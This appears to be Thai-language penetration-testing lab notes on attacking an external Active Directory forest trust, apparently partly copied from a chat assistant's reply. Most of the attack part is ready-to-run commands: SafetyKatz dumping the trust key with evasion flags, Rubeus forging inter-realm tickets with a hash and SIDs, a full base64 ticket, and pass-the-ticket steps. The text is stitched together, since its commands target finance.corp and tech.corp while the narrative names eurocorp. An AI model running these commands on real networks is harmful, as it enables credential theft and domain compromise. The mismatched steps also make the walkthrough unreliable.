# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
.\Loader.exe -path .\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
.\Loader.exe -path .\Rubeus.exe -args "evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /nowrap"
```


```powershell
.\Loader.exe -path .\Rubeus.exe -args evasive-silver /service:krbtgt/tech.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-1600556212-896947471-994435180 /sids:S-1-5-21-3132463012-610816204-3671931044-519 /ldap /user:techadmin /nowrap
```

```powershell
.\Rubeus.exe evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /domain:finance.corp /id:500 /groups:512,519,544,513 /nowrap /domain:finance.corp
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

| Entry                        | ใช้เมื่อไหร่                                   |
| ---------------------------- | ---------------------------------------------- |
| **[In] dollarcorp→eurocorp** | ✅ ปลอมตั๋วไปโจมตี eurocorp (Obj.20)            |
| [Out] eurocorp→dollarcorp    | ถ้า eurocorp โจมตี dollarcorp กลับ             |
| [In-1]                       | key เก่า ไม่ใช้แล้ว                            |
| [In] dollarcorp→moneycorp    | ใช้สำหรับ Obj.18 (child→parent) คนละ objective |

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**


```powershell
.\Loader.exe -path .\Rubeus.exe -args asktgs /service:cifs/finance.corp /dc:tech-dc.tech.corp /ptt /ticket:doIFATCCBP2gAwIBBaEDAgEWooIECzCCBAdhggQDMIID/6ADAgEFoQsbCVRFQ0guQ09SUKIeMBygAwIBAqEVMBMbBmtyYnRndBsJdGVjaC5jb3Jwo4IDyTCCA8WgAwIBF6EDAgEDooIDtwSCA7OoyOU2iOaXqwo2BVhgUypjjnZOnKr91jP8OqVBCv+uab09eBNY4nwlLJEpynF+nkwjj4la8ldAMjAahjLLKpTj5ttraC52Z/8H2VxRCF/H+zNOvpc/K82nw5lGzzkJ82IkQb2FkfF7/dM+Bn4E/aAbTjx7c3w9unyeqFNrB1RcsgVAWnvIA0F39sJB/X6EdjBWVxdlVHaSAteAOhQuKZG4GYSd7LfXnIVoWpv9iLvi5LI/RVQVe36ORsZ10CKgCEmVuXrkCFESqLzGkY7nGKaJW9OIzvVRHcg+K+b9ZpzgKwbN5DRdLFajiPQpA4ccpdk22xZYUOlPI+Aeu2bDwdF/YG/3FQG5TDNX/aM5b89JpH5yRj68/ilnOu4MndxzkjRxOeBJWfPZA4mzCHgnKUEOlYKxVMfbNy3nxGQb2jWhO5UdWaGGX6Jns+FkVd8nBQg5P2J0HM/YSn5bA30yLWJ2FCs5lNvwAwSiQNKcdmmwkQnOPKUk1nc4jQjWerlHWbcJUvu5wzRc2OD2QzZ4Rd2VPm8d2ucWqUugBE1dAK01hGT/yqCeWSInDaAJwF0DFNLMf2fXlDrjs146DLfVAwUQ6gq5Kmgg2/2HW/zJTiHarZ/Emvho5Cigh/54eA3CA+1c9CTuci0sJ8Bwaeohil5DvHpgoTmlz782fUFPRXNuXJk3O4TzyHpfEI+cWC7SjqsoH7nZO38eYRUdu1/KUNym48QLaGA3ZJQcZRyrs5TtxSdk5+iIF4+AmKZ9zoSLyASRDi8U4ZHFunJ+QJhnEIie/K1Pss9mV3GqNU8gcIsVfzsqeMd6R+j/7g6qvuPcEu4MNdujJyPqMzMJ0FNwDR44xXfuiS12pkwl8QHwh/vloP+jn8lrkUXOuoBQ5l5f4H3ybifyqHpfOTuQ+evVuvWIObER+g5bXZAJVUTiFPx97ItEagGvOml42X7FeI1h7Qm421rLxKPqJ2zSublVkchxu6VnBB1kIdrVDlP5EpzSnPfwHCkWhrcCn7lY7grGb7aK1YRsiBFIkumQ6dHU4FuRGxs6UCZfkLpxaY5CoVIOur0l4iiqEPTey5K9YrGsy4jf7WqhmCiRRkr6sSdENw7+9kGHyqRIT69GpS6DggpQuNNB4PCxksla+gbPFnroLNOQPY0wKJNiYSvngm7zSLXKUZct2KsmRpKeTBHPHe6sH/lUEKW+9tpL1qG67zoZI9HUqOQklU8adCZJun27jgYwS+svGUY3Md4Gfu0NXFDDz30OF6OB4TCB3qADAgEAooHWBIHTfYHQMIHNoIHKMIHHMIHEoBswGaADAgEXoRIEEPxqXs12qrJsUV0Gg81bZL2hCxsJVEVDSC5DT1JQohYwFKADAgEBoQ0wCxsJdGVjaGFkbWluowcDBQBAoAAApBEYDzIwMjYwOTIyMTIwMTIzWqURGA8yMDI2MDkyMjEyMDEyM1qmERgPMjAyNjA5MjIyMjAxMjNapxEYDzIwMjYwOTI5MTIwMTIzWqgLGwlURUNILkNPUlCpHjAcoAMCAQKhFTATGwZrcmJ0Z3QbCXRlY2guY29ycA==
```

```powershell
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?




```powershell
# forge inter-realm ticket ในชื่อ FINANCE$
.\Rubeus.exe evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /domain:finance.corp /id:500 /groups:512,519,544,513 /nowrap /domain:finance.corp
```

หรือลอง inter-realm จริงๆ โดยใช้ TGT ของ FINANCE$:

```powershell
# ขอ TGT จริงของ FINANCE$ ก่อน
.\Rubeus.exe asktgt /user:FINANCE$ /ntlm:837402eafa59aa1cc1155ed08f112df3 /domain:tech.corp /dc:tech-dc.tech.corp /nowrap

# แล้วขอ inter-realm ticket เข้า finance.corp
.\Rubeus.exe asktgs /service:krbtgt/finance.corp /dc:tech-dc.tech.corp /ticket:doI... /ptt

# แล้วขอ cifs
.\Rubeus.exe asktgs /service:cifs/finance-dc.finance.corp /dc:finance-dc.finance.corp /ptt
```

ลองเลยครับ!